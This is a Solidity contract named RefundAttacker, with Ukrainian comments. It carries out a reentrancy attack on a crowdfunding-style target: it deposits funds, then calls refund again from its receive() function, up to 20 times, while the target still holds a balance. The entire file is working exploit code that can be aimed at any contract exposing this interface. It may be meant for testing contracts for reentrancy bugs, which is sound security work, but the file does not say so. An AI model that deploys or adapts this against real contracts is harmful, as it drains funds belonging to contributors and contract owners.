// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface ITarget {
    function contribute() external payable;
    function contribute(uint256 id) external payable;
    function refund() external;
    function refund(uint256 id) external;
}

/// @title Контракт-атакувальник: повторно входить у refund з receive()
contract RefundAttacker {
    ITarget public immutable target;
    bool public immutable withId;
    uint256 public campaignId;
    uint256 public reentries;

    constructor(ITarget target_, bool withId_) {
        target = target_;
        withId = withId_;
    }

    function deposit(uint256 id) external payable {
        campaignId = id;
        if (withId) target.contribute{value: msg.value}(id);
        else target.contribute{value: msg.value}();
    }

    function attack() external {
        _refund();
    }

    receive() external payable {
        // повторно викликаємо refund, поки в цілі є кошти
        if (address(target).balance >= msg.value && reentries < 20) {
            reentries++;
            _refund();
        }
    }

    function _refund() private {
        if (withId) target.refund(campaignId);
        else target.refund();
    }
}
